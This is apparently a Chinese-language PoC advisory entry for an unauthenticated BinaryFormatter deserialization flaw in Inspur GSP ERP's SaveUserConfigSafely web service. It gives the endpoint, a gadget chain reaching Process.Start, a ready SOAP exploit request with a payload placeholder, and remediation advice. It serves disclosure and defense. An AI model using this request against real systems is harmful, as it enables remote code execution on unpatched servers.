---
title: 浪潮GSP企业管理软件 AppFrameworkWebService.SaveUserConfigSafely 未认证反序列化漏洞
cve: ''
severity: 严重
type: 反序列化漏洞
vendor: 浪潮
product: 浪潮GSP企业管理软件
published: '2026-12-09'
poc: Public
language: http
source: 某新能源企业 ERP（授权测试补录）
references:
  - https://haiyue.inspur.com/ecloud/cslm/cpaqgg/2025070216284457722/index.html
biupoc_url: ''
---

# 浪潮GSP企业管理软件 AppFrameworkWebService.SaveUserConfigSafely 未认证反序列化漏洞

> 来源：本机授权渗透测试补录（2026-12-09），与厂商 INSPUR-GS 系列反序列化公告同类。
> 仅用于安全研究与授权测试。

## 概要

- **危害等级**：严重
- **漏洞类型**：反序列化漏洞（BinaryFormatter）
- **影响产品**：浪潮 GSP/GS 企业管理软件
- **接口**：`/cwbase/gsp/webservice/applicationframeworkwebservice/appframeworkwebservice.asmx`
- **方法**：`SaveUserConfigSafely(String gspuserconfig, Boolean protobuf)`
- **认证**：不需要

## 发现路径

该服务路径来自公开客户端配置：

```text
GET /cwbase/smartclient/GSPUniversalConfiguration.zip   （无需登录）
  └─ gspuniversalconfiguration.config
       <add ItemCode="01" Value="GSP/webservice/ApplicationFrameworkWebService/AppFrameworkWebService.asmx" />
```

## 漏洞描述

当 `protobuf=false` 时，`gspuserconfig` 参数经 Base64 解码后交给
`Genersoft.Platform.Core.Common.Serializer.Deserialize<TObject>(String)` →
`BinaryFormatter.Deserialize`，无类型白名单。

构造 `SortedSet<string> + ComparisonComparer + DelegateSerializationHolder` gadget，
可把任意两参数静态方法（`File.WriteAllText`、`Process.Start`）作为比较委托执行。
反序列化在业务类型转换之前完成，因此响应虽是 `InvalidCastException`，副作用已经发生。

## PoC

```http
POST /cwbase/gsp/webservice/applicationframeworkwebservice/appframeworkwebservice.asmx HTTP/1.1
Host: {{Hostname}}
Content-Type: text/xml; charset=utf-8
SOAPAction: "http://tempuri.org/SaveUserConfigSafely"

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <SaveUserConfigSafely xmlns="http://tempuri.org/">
      <gspuserconfig>{{base64_binaryformatter_payload}}</gspuserconfig>
      <protobuf>false</protobuf>
    </SaveUserConfigSafely>
  </soap:Body>
</soap:Envelope>
```

payload 生成（Linux/mono）：`gen_write.exe <目标路径> <内容文件> <输出.bin>`，
`.bin` 做 Base64 填入 `gspuserconfig`。

## 验证要点

- 响应 HTTP 500，SOAP Fault 为
  `System.InvalidCastException`（SortedSet → List<GSPUserConfigSetting>），
  说明反序列化已执行；
- 写入的文件可通过 Web 路径直接读取（如写 `.txt` 后 GET 200）；
- 与 `GSPUpdaterWebService` 是**同一产品的不同接口**：后者被修复后，本接口仍可能可用。

## 修复建议

升级到含 INSPUR-GS 反序列化补丁的版本；`gspuserconfig` 使用白名单序列化器；
限制该 WebService 的对外暴露。
